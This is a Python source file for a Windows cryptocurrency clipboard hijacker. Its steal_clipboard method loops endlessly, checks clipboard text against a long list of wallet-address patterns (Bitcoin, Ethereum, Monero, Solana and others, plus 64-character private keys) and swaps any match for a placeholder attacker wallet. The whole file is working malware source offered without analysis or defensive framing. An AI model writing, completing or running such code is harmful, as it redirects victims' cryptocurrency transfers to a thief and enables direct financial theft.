import re
import time
import win32clipboard # OpenClipboard, GetClipboardData, CloseClipboard, SetClipboardText,EmptyClipboard


class Clipboard:
    def __init__(self) -> None:
        self.crypto_patterns = [
    # Bitcoin legacy (P2PKH, P2SH)
    r"^(?:[13][a-km-zA-HJ-NP-Z1-9]{25,34}|[LM][a-km-zA-HJ-NP-Z1-9]{26,33})$",
    
    # Bitcoin Bech32 (SegWit) & Litecoin Bech32
    r"^(?:bc1|tb1|bcrt1|ltc1)[ac-hj-np-z02-9]{11,71}$",
    
    # Ethereum & EVM (0x + 40 hex)
    r"^0x[a-fA-F0-9]{40}$",
    
    # Dogecoin (D...)
    r"^D{1}[5-9A-HJ-NP-U]{1}[1-9A-HJ-NP-Za-km-z]{32}$",
    
    # Dash (X...)
    r"^X[1-9A-HJ-NP-Za-km-z]{33}$",
    
    # Zcash (t... / z...)
    r"^[tz][0-9a-zA-Z]{34}$",
    
    # Monero (4, 8)
    r"^(?:4|8)[0-9AB][1-9A-HJ-NP-Za-km-z]{93}$",
    
    # Ripple (r...)
    r"^r[0-9a-zA-Z]{24,34}$",
    
    # Stellar (G...)
    r"^G[0-9a-zA-Z]{55}$",
    
    # NEO (A...)
    r"^A[0-9a-zA-Z]{33}$",
    
    # Tezos (tz1, tz2, tz3, KT1)
    r"^[PT][a-km-zA-HJ-NP-Z1-9]{34}$",
    
    # Binance Chain (bnb1...)
    r"^bnb1[ac-hj-np-z02-9]{11,71}$",
    
    # Cosmos (cosmos1...)
    r"^cosmos1[ac-hj-np-z02-9]{38}$",
    
    # Cardano (addr1...)
    r"^addr1[0-9a-z]{58,100}$",
    
    # Bitcoin Cash (bitcoincash:q/p or q/p)
    r"^(?:bitcoincash:)?(?:q|p)[a-z0-9]{41}$",
    
    # Solana (base58 ~44 chars)
    r"^[1-9A-HJ-NP-Za-km-z]{32,44}$",
    
    # Tron (T...)
    r"^T[a-zA-Z0-9]{33}$",
    
    # Avalanche C-chain / X-chain / P-chain
    r"^(?:X-avax|P-avax)[a-zA-Z0-9]{39}$",
    
    # Generic 58-char base58 (like IPFS, some crypto)
    r"^[A-Z2-7]{58}$",
    
    # 64-char hex (private keys, hashes) with optional 0x
    r"^(?:0x)?[a-fA-F0-9]{64}$",
    
    # Domain-like pattern (not strictly crypto address)
    r"^[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.[a-zA-Z]{2,}$",
    
    # Catch-all for other base58 addresses
    r"^[1-9A-HJ-NP-Za-km-z]{32,44}$"
] 
        
        
        
        
    def steal_clipboard(self):
        
        walles_addres_change = "Enter The Wallet Addres"
        while True:
            try:
                win32clipboard.OpenClipboard()
                data = win32clipboard.GetClipboardData()
                win32clipboard.CloseClipboard()
                data = str(data)
                for pattern in self.crypto_patterns:
                    if re.match(pattern, data) and data != walles_addres_change:
                        win32clipboard.OpenClipboard()
                        win32clipboard.EmptyClipboard()
                        win32clipboard.SetClipboardText(walles_addres_change)
                        win32clipboard.CloseClipboard()
                        time.sleep(2)
            except Exception:
                time.sleep(2)
                continue
            
if __name__ == '__main__':
    done = Clipboard()         
    done.steal_clipboard()